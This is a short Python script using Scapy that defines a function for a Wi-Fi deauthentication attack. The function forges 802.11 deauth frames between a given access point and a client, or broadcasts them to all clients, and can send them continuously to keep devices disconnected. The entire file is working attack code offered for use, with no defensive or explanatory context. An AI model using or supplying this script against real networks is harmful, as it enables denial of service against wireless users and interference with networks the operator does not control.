from scapy.all import RadioTap, Dot11, Dot11Deauth, sendp

def deauth_attack(iface, ap_mac, client_mac=None, count=100, continuous=False):
    target = client_mac if client_mac else "ff:ff:ff:ff:ff:ff"

    # AP to Client
    pkt1 = RadioTap() / Dot11(
        type=0, subtype=12,
        addr1=target,
        addr2=ap_mac,
        addr3=ap_mac
    ) / Dot11Deauth(reason=7)

    # Client to AP
    pkt2 = RadioTap() / Dot11(
        type=0, subtype=12,
        addr1=ap_mac,
        addr2=target,
        addr3=ap_mac
    ) / Dot11Deauth(reason=7)

    label = client_mac if client_mac else "ALL clients (broadcast)"

    print(f"\n[*] Deauthing: {label}")
    print(f"[*] Target AP: {ap_mac}")
    print(f"[*] Mode: {'Continuous' if continuous else f'{count} frames'} | Ctrl+C to stop")

    try:
        sendp(
            [pkt1, pkt2],
            iface=iface,
            count=count if not continuous else 0,
            loop=1 if continuous else 0,
            inter=0.01,
            verbose=False
        )
        print("\n[+] Deauth finished.")
    except KeyboardInterrupt:
        print("\n[*] Deauth stopped by user.")
